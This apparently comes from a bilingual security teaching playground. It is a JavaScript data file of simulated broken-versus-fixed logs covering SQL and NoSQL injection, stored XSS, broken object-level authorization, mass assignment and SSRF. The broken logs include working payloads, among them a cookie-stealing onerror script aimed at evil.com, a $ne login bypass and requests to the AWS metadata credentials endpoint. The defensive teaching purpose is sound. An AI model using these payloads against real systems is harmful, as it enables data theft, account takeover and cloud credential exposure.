/* Case 16 extras. Log prefixes: "> " request, "i " info, "w " warning, "e " error, "# " comment ("EN ||| TR"). */
(function () {
  const T = (en, tr) => ({ en, tr });
  (window.PLAYGROUND_EXTRAS = window.PLAYGROUND_EXTRAS || {})['16'] = {
    injection: {
      whatIf: [
        T('One injectable query is usually enough to read the whole database: other tenants\' customers, password hashes, API keys stored in tables. Automated tools (sqlmap) find and exploit these holes in minutes.', 'Enjeksiyona açık tek bir sorgu genelde bütün veritabanını okumaya yeter: diğer tenant\'ların müşterileri, şifre hash\'leri, tablolarda saklanan API anahtarları. Otomatik araçlar (sqlmap) bu açıkları dakikalar içinde bulup sömürür.'),
        T('Command injection is even worse: the attacker runs programs on your server with your application\'s permissions, and from there can read secrets and move into the rest of the network.', 'Komut enjeksiyonu daha da kötüdür: saldırgan, uygulamanın yetkileriyle sunucunda program çalıştırır; oradan secret\'ları okuyup ağın geri kalanına geçebilir.'),
      ],
      logs: {
        nest: {
          broken: [
            "> GET /customers?q=' OR '1'='1' --",
            "i [SQL] SELECT … WHERE tenant_id = 't_42' AND name ILIKE '%' OR '1'='1' --%'",
            'w 200 OK: 48,000 rows (all tenants)',
            '# The attacker now has every customer\'s email. ||| Saldırganın artık her müşterinin e-postası var.',
          ],
          fixed: [
            "> GET /customers?q=' OR '1'='1' --",
            'i [SQL] SELECT … WHERE tenant_id = $1 AND name ILIKE $2  params: [t_42, "%\' OR \'1\'=\'1\' --%"]',
            'i 200 OK: 0 rows',
          ],
        },
        dotnet: {
          broken: [
            "> GET /customers?q=' OR 1=1 --",
            "info: Executed DbCommand … LIKE '%' OR 1=1 --%'",
            'warn: 48,000 rows returned',
          ],
          fixed: [
            "> GET /customers?q=' OR 1=1 --",
            'info: Executed DbCommand [Parameters=[p0=t_42, p1=%\' OR 1=1 --%]] … LIKE @p1',
          ],
        },
        react: {
          broken: [
            '> POST /api/login {"email":"admin@shop.com","apiKey":{"$ne":null}}',
            'i [mongo] findOne({ email, apiKey: { $ne: null } }) → admin',
            'w 200 token issued for admin@shop.com',
          ],
          fixed: [
            '> POST /api/login {"email":"admin@shop.com","apiKey":{"$ne":null}}',
            'i [zod] apiKey: Expected string, received object → 400',
          ],
        },
      },
    },

    xss: {
      whatIf: [
        T('Stored XSS runs for everyone who opens the page, including admins. A script running in an admin\'s browser can create new admin accounts or change prices with the admin\'s own session.', 'Stored XSS sayfayı açan herkes için çalışır, adminler dahil. Bir admin\'in tarayıcısında çalışan bir script, admin\'in kendi oturumuyla yeni admin hesapları oluşturabilir ya da fiyatları değiştirebilir.'),
        T('If tokens are kept in localStorage, one XSS hole lets the script copy them and keep using the accounts long after the page is closed.', 'Token\'lar localStorage\'da tutuluyorsa tek bir XSS açığı, script\'in onları kopyalamasına ve sayfa kapandıktan çok sonra bile hesapları kullanmaya devam etmesine izin verir.'),
      ],
      logs: {
        nest: {
          broken: [
            '> PUT /products/p_7/description <p>Great!</p><img src=x onerror="fetch(\'//evil.com?\'+document.cookie)">',
            'i saved as-is',
            '> GET /products/p_7 (visitor 1…n)',
            'w [evil.com] received 1,284 requests with visitor data',
          ],
          fixed: [
            '> PUT /products/p_7/description <p>Great!</p><img src=x onerror="…">',
            'i [DOMPurify] removed attribute onerror',
            'i saved: <p>Great!</p><img src="x">',
            'i [CSP] script-src \'self\' active on storefront',
          ],
        },
        dotnet: {
          broken: [
            '> POST /admin/products/7 DescriptionHtml=<svg onload=…>',
            'info: Rendered with Html.Raw',
          ],
          fixed: [
            '> POST /admin/products/7 DescriptionHtml=<svg onload=…>',
            'info: HtmlSanitizer removed <svg> (not allowed)',
          ],
        },
        react: {
          broken: [
            'i render <a href="javascript:fetch(…)">Visit seller</a>',
            'w Warning: A future version of React will block javascript: URLs',
            'e click → script runs',
          ],
          fixed: [
            'i safeUrl("javascript:…") → undefined',
            'i render <a rel="noopener noreferrer">Visit seller</a> (no href)',
          ],
        },
      },
    },

    bola: {
      whatIf: [
        T('BOLA is the most common API hole because it hides behind a working login. Ids in URLs are easy to change, and sequential ids let a short script download every customer\'s data.', 'BOLA en yaygın API açığıdır, çünkü çalışan bir girişin arkasına saklanır. URL\'deki id\'leri değiştirmek kolaydır ve sıralı id\'ler, kısa bir script\'in her müşterinin verisini indirmesine izin verir.'),
        T('In a multi-tenant SaaS, one such leak means telling every affected company that their data was exposed, which in many countries is a legal obligation (GDPR / KVKK).', 'Çok kiracılı bir SaaS\'ta tek bir böyle sızıntı, etkilenen her şirkete verilerinin açığa çıktığını bildirmek demektir; bu birçok ülkede yasal bir zorunluluktur (GDPR / KVKK).'),
      ],
      logs: {
        nest: {
          broken: [
            '> GET /tenants/43/invoices/inv_9001 (user u_5, tenant 42)',
            'i [auth] JWT valid',
            'w 200 OK: invoice of "Rival Ltd." (tenant 43)',
          ],
          fixed: [
            '> GET /invoices/inv_9001 (user u_5, tenant 42 from JWT)',
            'i [db] WHERE id = inv_9001 AND tenant_id = 42 → 0 rows',
            'i 404 Not Found',
          ],
        },
        dotnet: {
          broken: [
            '> GET /invoices/9a1f… (tenant 42)',
            'info: FindAsync → Invoice (TenantId 43)',
          ],
          fixed: [
            '> GET /invoices/9a1f… (tenant 42)',
            'info: Query filter TenantId = 42 applied → null → 404',
          ],
        },
        react: {
          broken: [
            '> curl -X DELETE /api/users/7 -H "Authorization: Bearer <normal user>"',
            'w 204 No Content: user 7 deleted',
          ],
          fixed: [
            '> curl -X DELETE /api/users/7 -H "Authorization: Bearer <normal user>"',
            'i [RolesGuard] required: admin, has: member → 403',
          ],
        },
      },
    },

    massassign: {
      whatIf: [
        T('Any field on the table becomes writable by any user: role, tenant, credit balance, "email verified", "subscription plan". The attacker only has to guess the field name, and API responses often reveal it.', 'Tablodaki her alan her kullanıcı tarafından yazılabilir hale gelir: rol, tenant, kredi bakiyesi, "e-posta doğrulandı", "abonelik planı". Saldırganın sadece alan adını tahmin etmesi gerekir; API cevapları da çoğu zaman bunu ele verir.'),
        T('Returning entities leaks the other direction: password hashes, reset tokens and internal notes end up in responses and browser caches.', 'Entity dönmek diğer yönde sızdırır: şifre hash\'leri, sıfırlama token\'ları ve iç notlar cevaplara ve tarayıcı cache\'lerine düşer.'),
      ],
      logs: {
        nest: {
          broken: [
            '> PATCH /me {"name":"Ali","role":"admin"}',
            'i [db] UPDATE users SET name = Ali, role = admin WHERE id = u_5',
            'w 200 {"id":"u_5","role":"admin","passwordHash":"$2b$12$…"}',
          ],
          fixed: [
            '> PATCH /me {"name":"Ali","role":"admin"}',
            'i [zod] Unrecognized key(s) in object: \'role\' → 400',
            '> PATCH /me {"name":"Ali"}',
            'i 200 {"id":"u_5","name":"Ali","bio":null}',
          ],
        },
        dotnet: {
          broken: [
            '> PUT /me {"name":"Ali","role":"Admin","isEmailVerified":true}',
            'info: UPDATE Users SET Name, Role, IsEmailVerified, …',
          ],
          fixed: [
            '> PUT /me {"name":"Ali","role":"Admin"}',
            'info: UPDATE Users SET Name = @p0, Bio = @p1',
          ],
        },
        react: {
          broken: [
            '> PATCH /me {…currentUser (12 fields), name}',
            'w email reverted to an old value',
          ],
          fixed: [
            '> PATCH /me {"name":"Ali","bio":"…"}',
          ],
        },
      },
    },

    ssrf: {
      whatIf: [
        T('With the instance\'s AWS credentials, an attacker can do whatever that server\'s IAM role allows: read every S3 bucket, read secrets, sometimes start new machines. This is how the 2019 Capital One breach happened.', 'Sunucunun AWS kimlik bilgileriyle saldırgan, o sunucunun IAM rolünün izin verdiği her şeyi yapabilir: her S3 bucket\'ını okumak, secret\'ları okumak, bazen yeni makineler başlatmak. 2019 Capital One sızıntısı böyle oldu.'),
        T('Even without a cloud, SSRF reaches internal admin panels, databases and caches that were "safe" only because they weren\'t on the internet.', 'Bulut olmasa bile SSRF, sadece internette olmadıkları için "güvenli" sayılan iç admin panellerine, veritabanlarına ve cache\'lere ulaşır.'),
      ],
      logs: {
        nest: {
          broken: [
            '> POST /chat/messages "look: http://169.254.169.254/latest/meta-data/iam/security-credentials/api-role"',
            'i [preview] GET http://169.254.169.254/… → 200',
            'w preview snippet: {"AccessKeyId":"ASIA…","SecretAccessKey":"…"}',
          ],
          fixed: [
            '> POST /chat/messages "look: http://169.254.169.254/…"',
            'w [preview] blocked address 169.254.169.254 (link-local)',
            '> POST /chat/messages "https://evil.com/r" (302 → http://localhost:6379)',
            'i [preview] redirect not followed, no preview',
          ],
        },
        dotnet: {
          broken: [
            '> GET /preview?url=http://169.254.169.254/latest/meta-data/',
            'info: 200 ami-id, iam/, instance-id …',
          ],
          fixed: [
            '> GET /preview?url=http://169.254.169.254/latest/meta-data/',
            'warn: ConnectCallback: Blocked address',
          ],
        },
        react: {
          broken: [
            '> POST /api/me/avatar/from-url {"url":"http://10.0.3.17:8080/admin"}',
            'w [server] fetched internal page (14 KB)',
          ],
          fixed: [
            'i [browser] fetch http://10.0.3.17:8080/admin → network error',
            'i nothing sent to the server',
          ],
        },
      },
    },
  };
})();
